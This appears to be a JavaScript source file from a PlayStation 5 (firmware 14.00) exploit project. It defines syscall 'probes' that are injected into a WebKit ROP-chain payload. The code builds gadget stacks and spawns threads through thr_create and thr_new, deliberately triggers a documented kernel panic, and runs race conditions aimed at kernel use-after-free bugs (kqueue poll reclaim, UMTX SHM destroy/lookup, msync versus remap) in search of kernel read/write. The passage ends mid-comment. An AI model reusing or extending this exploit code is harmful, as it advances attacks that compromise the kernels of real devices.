/*
 * AGGR_PROBES - named, parameterised syscall probes for the ONE-PIVOT aggressive
 * ROP chain on the PS5 14.00 bench.
 *
 * This file is injected by build_recon_stage.py into the served payload only
 * when AGGR_PROBE is set in the environment. It is a plain classic script; it
 * defines one global (AGGR_PROBES) and nothing else.
 *
 * Contract
 * --------
 * Every probe is `function (A) { ... }` where A supplies:
 *   A.malloc(n)              allocate n bytes in the stage arena, return pointer
 *   A.zero(ptr, n)           write n zero bytes at ptr
 *   A.write8/16/32/64(ptr,v) primitive writes
 *   A.write_string(ptr, s)   NUL-terminated string
 *   A.push(call)             append a call to the single linear ROP plan
 *   A.syscall(id, args)      build a syscall call object (return-into wrapper)
 *   A.callsLen()             number of calls queued so far
 *   A.meta                   the shared plan metadata object (window.aggr)
 *   A.spec                   parsed AGGR_PROBE_SPEC JSON (or null)
 *
 * A probe MUST set, before returning:
 *   A.meta.probe_start = first result slot index (1-based, = callsLen()+1 at push)
 *   A.meta.probe_count = number of calls it pushed
 * and MAY set:
 *   A.meta.probe_bufs  = { name: { ptr, size } }  buffers to hexdump post-pivot
 *
 * The post-pivot hook emits:
 *   PROBE_CALL i=<n>|slot=<s>|ret=<v>|hex=0x...
 *   PROBE_BUF  name=<n>|u0=0x...|hex=...
 */

var AGGR_PROBES = {
  // Control: no extra calls. Used to measure the baseline post-pivot hang rate
  // of KASLR alone, so a later hang can be attributed to the probe, not the pivot.
  noop: function (A) {},

  // ---------------------------------------------------------------
  // thr_create(430) PANIC PROBE.
  //
  // Documented + measured kernel panic on 14.10 (CHANGELOG "Phase 19";
  // probes 58e/76c/76d/76e/80a; CONTRIBUTORS "Cruby - first confirmed
  // thr_create(430) kernel panic on fw 14.10"): a ZEROED ucontext panics
  // (CS=0), while CS=0x43/SS=0x3B yields rv=-1 with real TIDs and no panic.
  // thr_create is confirmed reachable from WebContent through this exact ROP
  // chain and the 156d context layout transfers unchanged (INDEX p819 [M]).
  //
  // Arg order is FreeBSD/Sony thr_create(ctx*, id*, flags); sysent says 3 args.
  //
  //   variant "a"    fully zeroed 0x800 context  (the measured panic trigger)
  //   variant "b"    only the three documented gate fields set
  //                  (magic +0x108=0x480, flags +0x0d0=0, type +0x110=0x10000),
  //                  with RIP/RSP/CS/SS still zero
  //   variant "c"    SAFE CONTROL: gate fields + CS=0x43, SS=0x3B
  //                  (the 80a shape). Documented to return -1 with no panic.
  //                  A visible rv=-1 here proves our call really reaches the
  //                  kernel thr_create path with our context, so a later
  //                  panic on variant b can be attributed to CS=0.
  //   variant "both" attempt "a", then "b" (default)
  //
  // A short nanosleep after each attempt yields the CPU so the child thread is
  // scheduled while the parent is parked. If either path panics, the console
  // reboots and the pivot never returns; if both are rejected with -1 the chain
  // returns normally inside the hang window.
  //
  // spec: { "variant": "a"|"b"|"c"|"both", "park": <seconds> }
  thr_create_zero_ctx: function (A) {
    var s = A.spec || {};
    var variant = s.variant || 'both';
    var park = (s.park !== undefined) ? s.park : 4;
    var ts = A.malloc(16);
    A.zero(ts, 16);
    A.write64(ts, park);
    A.write64(ts + 8, 0);
    var ctx = A.malloc(0x800);
    var id = A.malloc(0x40);
    A.meta.probe_start = A.callsLen() + 1;
    var n = 0;
    var arm = function (mode) {
      A.zero(ctx, 0x800);
      A.zero(id, 0x40);
      if (mode !== 'zero') {
        A.write64(ctx + 0x108, 0x480);    // context magic (gate)
        A.write64(ctx + 0x0d0, 0);        // flags <= 7 (gate)
        A.write64(ctx + 0x110, 0x10000);  // type (gate)
      }
      if (mode === 'cs43') {
        A.write64(ctx + 0x98, 0x43);      // MC_CS (RPL3 selector)
        A.write64(ctx + 0xb0, 0x3b);      // MC_SS
      }
      A.push(A.syscall(430, [ctx, id, 0]));
      A.push(A.syscall(240, [ts, 0]));
      n += 2;
    };
    if (variant === 'a' || variant === 'both') arm('zero');
    if (variant === 'b' || variant === 'both') arm('gated');
    if (variant === 'c') arm('cs43');
    A.meta.probe_count = n;
    A.meta.probe_bufs = { ctx: { ptr: ctx, size: 0x40 }, id: { ptr: id, size: 0x20 } };
  },

  // ---------------------------------------------------------------
  // thr_create(430) WITH A VALID ENTRY POINT â€” the decisive follow-up.
  //
  // Variant a (zeroed ctx) and variant c (gates + CS=0x43/SS=0x3B, RIP/RSP=0)
  // BOTH killed the console on 14.00. So either
  //   (1) CS=0x43 does not gate the fault on 14.00 (divergence from 80a), or
  //   (2) the common factor is a NULL entry point, not CS, or
  //   (3) the real argument order is (id, ctx, flags) and the kernel has been
  //       parsing our zeroed id buffer as the context all along.
  //
  // This probe removes all three unknowns in one shot:
  //   * BOTH buffers are filled with the same complete, gated, VALID context,
  //     so the result is the same whichever pointer the kernel treats as ctx.
  //   * RIP points at the already-proven ring-3 syscall stub
  //     (native_context.targets.syscall_wrapper = libkernel lk_close+7).
  //   * RSP points at a real stack in the stage arena, pre-filled with a
  //     repeating [pop_rax, 240, syscall_wrapper] chain, and the entry
  //     registers ask for nanosleep(child_sleep), so a started child parks
  //     quietly instead of faulting and taking the loader down.
  //
  // Read the two dumped buffers afterwards: the kernel stores the new TID in
  // the id pointer (whichever argument that turns out to be). ret=0 + a
  // nonzero TID => a real thread started from WebContent on 14.00 and the
  // earlier console losses were the RIP=0 child, not a ucontext legalisation
  // panic. ret=-1 => the context was rejected; no panic expected.
  //
  // spec: { "park": <parent sleep s>, "child_sleep": <child nanosleep s> }
  thr_create_valid: function (A) {
    var s = A.spec || {};
    var park = (s.park !== undefined) ? s.park : 4;
    var child_sleep = (s.child_sleep !== undefined) ? s.child_sleep : 3600;
    var T = native_context.targets;
    var ts = A.malloc(16);
    A.zero(ts, 16);
    A.write64(ts, park);
    A.write64(ts + 8, 0);
    var cts = A.malloc(16);
    A.zero(cts, 16);
    A.write64(cts, child_sleep);
    A.write64(cts + 8, 0);
    var stack = A.malloc(0x1000);
    A.zero(stack, 0x1000);
    var top = stack + 0x1000 - 0x100;
    var q = top;
    for (var i = 0; i < 8; i++) {
      A.write64(q, T.pop_rax);          // after the syscall returns, reload RAX
      A.write64(q + 8, 240);            // SYS_nanosleep
      A.write64(q + 16, T.syscall_wrapper);
      q += 24;
    }
    var ctx = A.malloc(0x800);
    var id = A.malloc(0x800);
    var fill = function (buf) {
      A.zero(buf, 0x800);
      if (s.verified) {
        // Live-verified 14.00 recipe (corpus STATE.md 2026-11-29):
        // mcontext at +0x40, standard FreeBSD field offsets inside it.
        A.write64(buf + 0x48, cts);              // rdi
        A.write64(buf + 0x78, 240);              // rax = nanosleep
        A.write64(buf + 0xe0, T.ret);            // rip = ret gadget
        A.write64(buf + 0xe8, 0x43);             // cs
        A.write64(buf + 0xf0, 0x202);            // rflags
        A.write64(buf + 0xf8, top);              // rsp = child ROP stack
        A.write64(buf + 0x100, 0x3b);            // ss
        A.write64(buf + 0x108, 0x480);           // mc_len
        A.write64(buf + 0x110, 0x10000);         // fpformat NODEV
        A.write64(buf + 0x118, 0x20000);         // ownedfp NONE
        return;
      }
      A.write64(buf + 0x108, 0x480);              // context magic (gate)
      A.write64(buf + 0x0d0, 0);                  // flags (gate)
      A.write64(buf + 0x110, 0x10000);            // type (gate)
      A.write64(buf + 0x048, cts);                // RDI  = timespec
      A.write64(buf + 0x050, 0);                  // RSI
      A.write64(buf + 0x058, 0);                  // RDX
      A.write64(buf + 0x060, 0);                  // R10
      A.write64(buf + 0x068, 0);                  // R8
      A.write64(buf + 0x078, 240);                // RAX  = SYS_nanosleep
      A.write64(buf + 0x090, T.syscall_wrapper);  // MC_RIP (ring-3 stub)
      A.write64(buf + 0x098, 0x43);               // MC_CS
      A.write64(buf + 0x0a0, (s.rflags !== undefined) ? s.rflags : 0); // MC_RFLAGS
      A.write64(buf + 0x0a8, top);                // MC_RSP
      A.write64(buf + 0x0b0, 0x3b);               // MC_SS
    };
    fill(ctx);
    fill(id);
    A.meta.probe_start = A.callsLen() + 1;
    A.push(A.syscall(430, [ctx, id, 0]));
    A.push(A.syscall(240, [ts, 0]));
    A.meta.probe_count = 2;
    A.meta.probe_bufs = {
      ctx: { ptr: ctx, size: 0x20 },
      id: { ptr: id, size: 0x20 },
      stack: { ptr: top, size: 0x20 }
    };
  },


  // ---------------------------------------------------------------
  // thr_new(455) CHILD-THREAD PROBE.
  //
  // thr_create(430) has panicked the console with every context shape we
  // tried on 14.00 (zeroed, gated+CS43, fully valid RIP/RSP). thr_new is the
  // other documented thread-creation syscall: it takes a plain parameter
  // block, so no mcontext validation is involved at all:
  //
  //   struct thr_param {                        // size passed as arg2
  //     void (*start_func)(void *);  // +0
  //     void *arg;                  // +8
  //     char *stack_base;           // +16
  //     size_t stack_size;          // +24
  //     char *tls_base;             // +32
  //     size_t tls_size;            // +40
  //     pid_t *child_tid;           // +48
  //     pid_t *parent_tid;          // +56
  //     int flags;                  // +64 (32-bit)
  //     struct rtprio *rtp;         // +68
  //   };
  //
  // Layout is the one already used by the corpus's thr_new ROP scaffold.
  // start_func = pop_rsp gadget. The ENTIRE stack is filled with L, and
  // [L]=pop_rsp, [L+8]=L, so wherever the kernel's initial RSP lands the child
  // ends up spinning forever in  pop rsp; ret  - it never faults. A child
  // user-space fault kills the whole renderer, so this isolates "thr_new
  // blocked the parent" from "the child died and took us with it".
  //
  // spec: { "park": <parent sleep s> }
  thr_new_child: function (A) {
    var s = A.spec || {};
    var park = (s.park !== undefined) ? s.park : 4;
    var T = native_context.targets;
    var ts = A.malloc(16);
    A.zero(ts, 16);
    A.write64(ts, park);
    A.write64(ts + 8, 0);
    var bufs = {};
    var err = A.malloc(8);
    A.write64(err, 0);
    bufs['err'] = { ptr: err, size: 8 };
    // Creates a child (raw stack; opt-in second page-aligned child with
    // kids=2). Two markers bracket one infallible syscall:
    //   m1 = 0xcafebabe before getpid  => the child executed gadgets
    //   m2 = pid after getpid          => the syscall returned to the chain
    // So m1 set + m2 still 0xdeadbeef means the child stops inside the
    // syscall (thread killed), which is the TLS question.
    // A failing variant writes a code into err and does not abort the probe.
    var variant_no = 0;
    var build = function (tag, aligned) {
      variant_no++;
      try {
        var STACK = 0x1000;
        var raw = A.malloc(STACK + 0x1000);
        A.zero(raw, STACK + 0x1000);
        var stack = aligned ? ((raw + 0xfff) & ~0xfff) : raw;
        var L = stack + STACK - 0xa0;
        for (var j = 0; j < STACK; j += 8) A.write64(stack + j, L);
        var m1 = A.malloc(8);
        A.write64(m1, 0xdeadbeef);
        var m2 = A.malloc(8);
        A.write64(m2, 0xdeadbeef);
        var m3 = A.malloc(8);
        A.write64(m3, 0xdeadbeef);
        var futex = A.malloc(8);
        A.write64(futex, 0);
        var fake = A.malloc(0x1000);
        A.zero(fake, 0x1000);
        var name = A.malloc(32);
        A.write_string(name, '/nonexistent_probe');
        if ((s.shape || '') === 'failtest') {
          // child: m1 marker; open("/nonexistent_probe") which MUST fail;
          // store the return in m2. Surviving the failure proves the errno
          // path no longer faults (TLS question answered).
          A.write64(L, T.pop_rax);
          A.write64(L + 8, 0xcafebabe);
          A.write64(L + 16, T.pop_rdi);
          A.write64(L + 24, m1);
          A.write64(L + 32, T.store_rax);
          A.write64(L + 40, T.pop_rax);
          A.write64(L + 48, 5);              // SYS_open
          A.write64(L + 56, T.pop_rdi);
          A.write64(L + 64, name);
          A.write64(L + 72, T.pop_rsi);
          A.write64(L + 80, 0);
          A.write64(L + 88, T.syscall_wrapper);
          A.write64(L + 96, T.pop_rdi);
          A.write64(L + 104, m2);
          A.write64(L + 112, T.store_rax);   // m2 = open return (-1 if survived)
          A.write64(L + 120, T.pop_rsp);
          A.write64(L + 128, L + 120);       // spin
        } else {
        A.write64(L, T.pop_rax);
        A.write64(L + 8, 454);             // SYS__umtx_op
        A.write64(L + 16, T.pop_rdi);
        A.write64(L + 24, futex);
        A.write64(L + 32, T.pop_rsi);
        A.write64(L + 40, 3);              // UMTX_OP_WAKE
        A.write64(L + 48, T.pop_rdx);
        A.write64(L + 56, 1);              // wake one
        A.write64(L + 64, T.syscall_wrapper);
        A.write64(L + 72, T.pop_rdi);
        A.write64(L + 80, m2);
        A.write64(L + 88, T.store_rax);    // m2 = _umtx_op return
        A.write64(L + 96, T.pop_rax);
        A.write64(L + 104, 20);            // SYS_getpid
        A.write64(L + 112, T.syscall_wrapper);
        A.write64(L + 120, T.pop_rdi);
        A.write64(L + 128, m3);
        A.write64(L + 136, T.store_rax);   // m3 = pid
        A.write64(L + 144, T.pop_rsp);
        A.write64(L + 152, L + 144);       // spin
        }
        var param = A.malloc(0x68);
        A.zero(param, 0x68);
        A.write64(param, T.pop_rsp);      // start_func
        A.write64(param + 8, 0);          // arg
        A.write64(param + 16, stack);     // stack_base
        A.write64(param + 24, STACK);     // stack_size
        A.write64(param + 32, fake);     // tls_base: mapped stage buffer
        A.write64(param + 40, 0x1000);    // tls_size
        var child_tid = A.malloc(8);
        A.zero(child_tid, 8);
        // spec.ctid aims the kernel's TID store at a chosen address (kernel
        // pointer test: is child_tid written with a raw store or suword?)
        A.write64(param + 48, s.ctid ? BigInt(s.ctid) : child_tid); // child_tid
        A.write64(param + 56, 0);         // parent_tid
        A.write32(param + 64, 0);         // flags
        A.write64(param + 68, 0);         // rtp
        A.push(A.syscall(455, [param, 0x68]));
        bufs['m1_' + tag] = { ptr: m1, size: 8 };
        bufs['m2_' + tag] = { ptr: m2, size: 8 };
        bufs['m3_' + tag] = { ptr: m3, size: 8 };
        bufs['futex_' + tag] = { ptr: futex, size: 8 };
        bufs['fakefs_' + tag] = { ptr: fake, size: 8 };
        bufs['tid_' + tag] = { ptr: child_tid, size: 8 };
      } catch (e) {
        A.write64(err, variant_no);
      }
    };
    A.meta.probe_start = A.callsLen() + 1;
    build('raw', false);
    if (s.kids === 2) build('aligned', true);
    A.push(A.syscall(240, [ts, 0]));
    A.meta.probe_count = A.callsLen() - A.meta.probe_start + 1;
    A.meta.probe_bufs = bufs;
  },

  // ---------------------------------------------------------------
  // kqueue poll/close UAF: does a 320-byte M_TEMP poll array reclaim the
  // freed kqueue (0x128 -> 320 bin)?
  //
  //   parent: kqueue() [kq_fd], pipe() [pipe_fd],
  //           thr_new A(poll: entry0 = kq_fd, 39x pipe_fd, 1.5 s),
  //           100 ms, close(kq_fd), thr_new B(poll: 40x pipe_fd, 5 s),
  //           5.5 s
  //
  // A sleeps with its selfd linked into kq_sel. close() frees the kqueue
  // (poll holds no file reference while sleeping). At A's timeout the
  // TAILQ_REMOVE in selfdfree writes [kq_sel]=0 and [kq_sel+8]=kq_sel.
  // If B's 320-byte pollfd array reclaimed the kq slot, those writes hit
  // entries 10/11 of B's array; B's copyout of revents then shows 0xffff
  // (top half of kq_sel) instead of 0. Positive = M_TEMP shares the
  // M_KQUEUE bin. Negative is ambiguous between seldrain and no-reclaim.
  kq_poll_reclaim: function (A) {
    var s = A.spec || {};
    var T = native_context.targets;
    var NFDS = 40;
    var KFD = (s.kq_fd !== undefined) ? s.kq_fd : 5;
    var PFD = (s.pipe_fd !== undefined) ? s.pipe_fd : 6;
    var TO_A = (s.timeout_a !== undefined) ? s.timeout_a : 1500;
    var TO_B = (s.timeout_b !== undefined) ? s.timeout_b : 5000;
    var STACK = 0x1000;

    var ARR_A = A.malloc(8); A.zero(ARR_A, 8);
    var ARR_B = A.malloc(NFDS * 8); A.zero(ARR_B, NFDS * 8);
    A.write32(ARR_A, KFD);
    A.write16(ARR_A + 4, 1);                  // POLLIN
    for (var i = 0; i < NFDS; i++) {
      A.write32(ARR_B + i * 8, PFD);
      A.write16(ARR_B + i * 8 + 4, 1);
    }
    var PIPEFDS = A.malloc(8); A.zero(PIPEFDS, 8);
    var mA = A.malloc(8); A.write64(mA, 0xdeadbeef);
    var mB = A.malloc(8); A.write64(mB, 0xdeadbeef);
    var tsA = A.malloc(16); A.zero(tsA, 16);
    A.write64(tsA + 8, 100 * 1000000);        // 100 ms
    var tsB = A.malloc(16); A.zero(tsB, 16);
    A.write64(tsB + 8, (TO_B + 500) * 1000000);

    var mkPollChild = function (arr, nfds, timeoutMs, marker) {
      var stack = A.malloc(STACK);
      A.zero(stack, STACK);
      var L = stack + STACK - 0x100;
      for (var j = 0; j < STACK; j += 8) A.write64(stack + j, L);
      var q = 0;
      var em = function (v) { A.write64(L + q, v); q += 8; };
      em(T.pop_rax); em(209);                // SYS_poll
      em(T.pop_rdi); em(arr);
      em(T.pop_rsi); em(nfds);
      em(T.pop_rdx); em(timeoutMs);
      em(T.pop_rcx); em(0);
      em(T.pop_r8); em(0);
      em(T.syscall_wrapper);
      em(T.pop_rdi); em(marker);
      em(T.store_rax);                       // marker = poll return
      var park = q;
      em(T.pop_rsp); em(L + park);            // spin forever
      var param = A.malloc(0x68); A.zero(param, 0x68);
      A.write64(param, T.pop_rsp);            // start_func
      A.write64(param + 16, stack);           // stack_base
      A.write64(param + 24, STACK);           // stack_size
      var ctid = A.malloc(8); A.zero(ctid, 8);
      A.write64(param + 48, ctid);            // child_tid
      return param;
    };
    var pA = mkPollChild(ARR_A, 1, TO_A, mA);
    var pB = mkPollChild(ARR_B, NFDS, TO_B, mB);

    A.meta.probe_start = A.callsLen() + 1;
    A.push(A.syscall(362, []));               // kqueue -> KFD
    A.push(A.syscall(42, [PIPEFDS]));         // pipe -> PFD/PFD+1
    A.push(A.syscall(455, [pA, 0x68]));       // thread A: poll(kq)
    A.push(A.syscall(240, [tsA, 0]));         // 100 ms
    A.push(A.syscall(6, [KFD]));              // free the kqueue
    A.push(A.syscall(455, [pB, 0x68]));       // thread B: 320-byte array
    A.push(A.syscall(240, [tsB, 0]));         // past both timeouts
    A.meta.probe_count = A.callsLen() - A.meta.probe_start + 1;
    A.meta.probe_bufs = {
      arrB00: { ptr: ARR_B, size: 0x40 },
      arrB40: { ptr: ARR_B + 0x40, size: 0x40 },
      arrB80: { ptr: ARR_B + 0x80, size: 0x40 },
      arrBC0: { ptr: ARR_B + 0xc0, size: 0x40 },
      mA: { ptr: mA, size: 8 },
      mB: { ptr: mB, size: 8 },
      pipefds: { ptr: PIPEFDS, size: 8 }
    };
  },

  // ---------------------------------------------------------------
  // thr_new(455) child -> futex WAKE concurrency proof.
  //
  // The child sleeps 1s, then does _umtx_op(UMTX_OP_WAKE=3, 1) on a futex;
  // the parent immediately does _umtx_op(UMTX_OP_WAIT=2, expected 0) on the
  // same futex with a 4s timeout. Unlike the pipe test, the parent ALWAYS
  // returns (the wait times out), so a dump is guaranteed:
  //   parent WAIT returns 0    => the child really executed and woke us
  //   parent WAIT returns 60   => ETIMEDOUT: the child never ran
  //   any other value is logged verbatim
  //
  // spec: { "park": <parent wait timeout s> }
  thr_new_wake: function (A) {
    var s = A.spec || {};
    var park = (s.park !== undefined) ? s.park : 4;
    var T = native_context.targets;
    var futex = A.malloc(8);
    A.write64(futex, 0);
    var ts = A.malloc(16);
    A.zero(ts, 16);
    A.write64(ts, park);
    A.write64(ts + 8, 0);
    var cts = A.malloc(16);
    A.zero(cts, 16);
    A.write64(cts, 1);
    A.write64(cts + 8, 0);
    var STACK = 0x1000;
    var stack = A.malloc(STACK);
    A.zero(stack, STACK);
    var L = stack + STACK - 0x90;
    for (var j = 0; j < STACK; j += 8) A.write64(stack + j, L);
    A.write64(L, T.pop_rax);
    A.write64(L + 8, 240);             // nanosleep(cts = 1s)
    A.write64(L + 16, T.pop_rdi);
    A.write64(L + 24, cts);
    A.write64(L + 32, T.syscall_wrapper);
    A.write64(L + 40, T.pop_rax);
    A.write64(L + 48, 454);            // _umtx_op
    A.write64(L + 56, T.pop_rdi);
    A.write64(L + 64, futex);
    A.write64(L + 72, T.pop_rsi);
    A.write64(L + 80, 3);              // UMTX_OP_WAKE
    A.write64(L + 88, T.pop_rdx);
    A.write64(L + 96, 1);              // wake one
    A.write64(L + 104, T.syscall_wrapper);
    A.write64(L + 112, T.pop_rsp);
    A.write64(L + 120, L + 112);       // spin
    var param = A.malloc(0x68);
    A.zero(param, 0x68);
    A.write64(param, T.pop_rsp);       // start_func
    A.write64(param + 16, stack);      // stack_base
    A.write64(param + 24, STACK);      // stack_size
    var child_tid = A.malloc(8);
    A.zero(child_tid, 8);
    A.write64(param + 48, child_tid);  // child_tid
    A.meta.probe_start = A.callsLen() + 1;
    A.push(A.syscall(455, [param, 0x68]));
    A.push(A.syscall(454, [futex, 2, 0, 0, ts]));  // UMTX_OP_WAIT, 4s timeout
    A.meta.probe_count = 2;
    A.meta.probe_bufs = {
      child_tid: { ptr: child_tid, size: 8 },
      futex: { ptr: futex, size: 8 },
      stackloop: { ptr: L, size: 0x80 }
    };
  },

  // ---------------------------------------------------------------
  // _umtx_op(454) SHM ABI probe.
  //
  // The UMTX SHM destroy/wait race (CVE-2024-43102 shape) is the documented
  // kernel-R/W candidate that needs threads, and we now have thr_new children.
  // But the exact SHM ABI returns on 14.00 are unknown, so measure them first:
  //   CREAT(key, size) -> LOOKUP -> DESTROY -> LOOKUP
  // All four returns land in the dump as PROBE_CALL i=0..3.
  // Expected if the ABI guess is right: 0, 0, 0, then -1 (gone).
  umtx_shm_probe: function (A) {
    var SHARED = 0x32000000;
    var key = SHARED;
    A.meta.probe_start = A.callsLen() + 1;
    A.push(A.syscall(477, [SHARED, 0x10000, 3, 0x1001, -1, 0])); // shared page
    // _umtx_op(obj, op, val, uaddr1, uaddr2): for SHM the KEY is uaddr1 (4th
    // arg) and val carries the SHM flag (CREAT=1, LOOKUP=2, DESTROY=3).
    var mode = (A.spec && A.spec.mode) || 'full';
    A.push(A.syscall(454, [0, 25, 1, key, 0]));       // CREAT -> fd
    if (mode === 'cl') {
      A.push(A.syscall(454, [0, 25, 2, key, 0]));     // LOOKUP -> fd
      A.meta.probe_count = 2;
    } else if (mode === 'cdl') {
      A.push(A.syscall(454, [0, 25, 3, key, 0]));     // DESTROY -> 0
      A.push(A.syscall(454, [0, 25, 2, key, 0]));     // LOOKUP after destroy -> -1
      A.meta.probe_count = 3;
    } else {
      A.push(A.syscall(454, [0, 25, 2, key, 0]));     // LOOKUP -> fd
      A.push(A.syscall(454, [0, 25, 3, key, 0]));     // DESTROY -> 0
      A.push(A.syscall(454, [0, 25, 2, key, 0]));     // LOOKUP after destroy -> -1
      A.meta.probe_count = 4;
    }
    A.meta.probe_bufs = {};
  },

  // ---------------------------------------------------------------
  // UMTX SHM destroy/lookup RACE, v0.
  //
  // P28 showed _umtx_op(454, SHM=25) create/lookup/destroy all return 0 on a
  // MAP_SHARED page. Now run the two sides concurrently:
  //   child  loops  _umtx_op(SHARED, 25, LOOKUP=2)   forever
  //   parent maps+creates, sleeps 2s, then DESTROY=3 x8, sleeps 1s, returns
  // If a lookup lands on the object after destroy freed it, the outcome is a
  // kernel panic (console down), a renderer hang, or a clean return with no
  // effect. Any of the first two is a positive race signal; a clean return
  // means the window was missed or the object is properly refcounted.
  //
  // spec: { "park": <parent park s> }
  thr_new_shm_race: function (A) {
    var s = A.spec || {};
    var SHARED = 0x32000000;
    var T = native_context.targets;
    var ts = A.malloc(16);
    A.zero(ts, 16);
    A.write64(ts, (s.park !== undefined) ? s.park : 2);
    A.write64(ts + 8, 0);
    var ts2 = A.malloc(16);
    A.zero(ts2, 16);
    A.write64(ts2, 1);
    A.write64(ts2 + 8, 0);
    var STACK = 0x1000;
    var stack = A.malloc(STACK);
    A.zero(stack, STACK);
    var L = stack + STACK - 0xa0;
    for (var j = 0; j < STACK; j += 8) A.write64(stack + j, L);
    var tsw = A.malloc(16);
    A.zero(tsw, 16);
    A.write64(tsw, 5);                // waiter timeout
    A.write64(tsw + 8, 0);
    var wm = A.malloc(8);
    A.write64(wm, 0xdeadbeef);        // WAIT return: 0 = woken, else error
    if ((s.shape || 'lookup') === 'wait') {
      // child: _umtx_op(SHARED, 25, WAIT=2, 0, timeout 5s) then spin.
      // A blocked waiter holds a reference to the SHM object, which is the
      // wide window the destroy path would have to race against.
      A.write64(L, T.pop_rax);
      A.write64(L + 8, 454);
      A.write64(L + 16, T.pop_rdi);
      A.write64(L + 24, SHARED);
      A.write64(L + 32, T.pop_rsi);
      A.write64(L + 40, 2);            // UMTX_OP_WAIT
      A.write64(L + 48, T.pop_rdx);
      A.write64(L + 56, 0);            // expected futex value
      A.write64(L + 64, T.pop_rcx);
      A.write64(L + 72, 0);
      A.write64(L + 80, T.pop_r8);
      A.write64(L + 88, tsw);          // timeout
      A.write64(L + 96, T.syscall_wrapper);
      A.write64(L + 104, T.pop_rdi);
      A.write64(L + 112, wm);
      A.write64(L + 120, T.store_rax); // wm = WAIT return (0 = woken)
      A.write64(L + 128, T.pop_rsp);
      A.write64(L + 136, L + 128);     // spin
    } else {
    // child loop: _umtx_op(SHARED, 25, 2, 0, 0)
    A.write64(L, T.pop_rax);
    A.write64(L + 8, 454);
    A.write64(L + 16, T.pop_rdi);
    A.write64(L + 24, SHARED);
    A.write64(L + 32, T.pop_rsi);
    A.write64(L + 40, 25);
    A.write64(L + 48, T.pop_rdx);
    A.write64(L + 56, 2);
    A.write64(L + 64, T.pop_rcx);
    A.write64(L + 72, 0);
    A.write64(L + 80, T.pop_r8);
    A.write64(L + 88, 0);
    A.write64(L + 96, T.syscall_wrapper);
    A.write64(L + 104, T.pop_rsp);
    A.write64(L + 112, L);             // loop forever
    }
    var param = A.malloc(0x68);
    A.zero(param, 0x68);
    A.write64(param, T.pop_rsp);       // start_func
    A.write64(param + 16, stack);      // stack_base
    A.write64(param + 24, STACK);      // stack_size
    var child_tid = A.malloc(8);
    A.zero(child_tid, 8);
    A.write64(param + 48, child_tid);
    A.meta.probe_start = A.callsLen() + 1;
    A.push(A.syscall(477, [SHARED, 0x10000, 3, 0x1001, -1, 0])); // shared map
    A.push(A.syscall(454, [SHARED, 25, 1, 0x1000, 0]));          // CREAT
    A.push(A.syscall(455, [param, 0x68]));                       // child loops LOOKUP
    if ((s.shape || 'lookup') === 'wait') {
      A.push(A.syscall(240, [ts, 0]));                           // let waiter block
      A.push(A.syscall(454, [SHARED, 25, 3, 0, 0]));             // DESTROY under waiter
      for (var k = 1; k <= 8; k++) {
        A.push(A.syscall(454, [SHARED + k * 0x1000, 25, 1, 0x1000, 0])); // reclaim spray
      }
      A.push(A.syscall(454, [SHARED, 3, 1, 0, 0]));              // UMTX_OP_WAKE, wake 1
      A.push(A.syscall(240, [ts2, 0]));                          // settle
    } else {
      A.push(A.syscall(240, [ts, 0]));                           // park
      var rounds = (s.rounds !== undefined) ? s.rounds : 8;
      for (var d = 0; d < rounds; d++) {
        A.push(A.syscall(454, [SHARED, 25, 3, 0, 0]));           // DESTROY
        A.push(A.syscall(454, [SHARED, 25, 1, 0x1000, 0]));      // CREAT again
      }
      A.push(A.syscall(240, [ts2, 0]));                          // settle
    }
    A.meta.probe_count = A.callsLen() - A.meta.probe_start + 1;
    A.meta.probe_bufs = {
      child_tid: { ptr: child_tid, size: 8 },
      waiter_ret: { ptr: wm, size: 8 },
      stackloop: { ptr: L, size: 0x80 }
    };
  },

  // ---------------------------------------------------------------
  // msync vs remap RACE (device-pager UAF shape, CVE-2026-49418 family).
  //
  // Child loops msync(ADDR, LEN, MS_INVALIDATE) on a shared mapping while
  // the parent replaces that mapping underneath it:
  //   8x mmap(MAP_FIXED|MAP_SHARED|MAP_ANON) over ADDR   (implicit tear-down)
  //   4x munmap(ADDR) + mmap(ADDR)                        (explicit tear-down)
  // The child survives msync errors (TLS is now usable), so any outcome
  // other than a clean parent return is a race signal:
  //   console DOWN  => kernel panic in the pager/map path (UAF)
  //   hang          => renderer wedged in the race
  //   clean return  => window missed / properly locked
  //
  // spec: { "park": <parent initial park s> }
  thr_new_vm_race: function (A) {
    var s = A.spec || {};
    var ADDR = 0x33000000;
    var LEN = 0x10000;
    var T = native_context.targets;
    var ts = A.malloc(16);
    A.zero(ts, 16);
    A.write64(ts, (s.park !== undefined) ? s.park : 1);
    A.write64(ts + 8, 0);
    var STACK = 0x1000;
    var stack = A.malloc(STACK);
    A.zero(stack, STACK);
    var L = stack + STACK - 0x80;
    for (var j = 0; j < STACK; j += 8) A.write64(stack + j, L);
    A.write64(L, T.pop_rax);
    A.write64(L + 8, 65);              // SYS_msync
    A.write64(L + 16, T.pop_rdi);
    A.write64(L + 24, ADDR);
    A.write64(L + 32, T.pop_rsi);
    A.write64(L + 40, LEN);
    A.write64(L + 48, T.pop_rdx);
    A.write64(L + 56, 2);              // MS_INVALIDATE
    A.write64(L + 64, T.syscall_wrapper);
    A.write64(L + 72, T.pop_rsp);
    A.write64(L + 80, L);              // loop
    var param = A.malloc(0x68);
    A.zero(param, 0x68);
    A.write64(param, T.pop_rsp);
    A.write64(param + 16, stack);
    A.write64(param + 24, STACK);
    var child_tid = A.malloc(8);
    A.zero(child_tid, 8);
    A.write64(param + 48, child_tid);
    A.meta.probe_start = A.callsLen() + 1;
    A.push(A.syscall(477, [ADDR, LEN, 3, 0x1001, -1, 0]));   // initial shared map
    A.push(A.syscall(455, [param, 0x68]));                   // child loops msync
    A.push(A.syscall(240, [ts, 0]));                         // let it settle
    for (var r = 0; r < 8; r++) {
      A.push(A.syscall(477, [ADDR, LEN, 3, 0x1011, -1, 0])); // MAP_FIXED remap
    }
    for (var r2 = 0; r2 < 4; r2++) {
      A.push(A.syscall(73, [ADDR, LEN]));                    // munmap
      A.push(A.syscall(477, [ADDR, LEN, 3, 0x1011, -1, 0])); // remap
    }
    A.meta.probe_count = A.callsLen() - A.meta.probe_start + 1;
    A.meta.probe_bufs = { child_tid: { ptr: child_tid, size: 8 }, stackloop: { ptr: L, size: 0x60 } };
  },

  // ---------------------------------------------------------------
  // Runtime gadget scan over libkernel text (JS-side, uses ARW read).
  //
  // The probe runs as JavaScript before the pivot, in the same scope as the
  // native framework, so it can call read_memory() to read the loaded
  // libkernel image and search for gadgets we do not have as offsets.
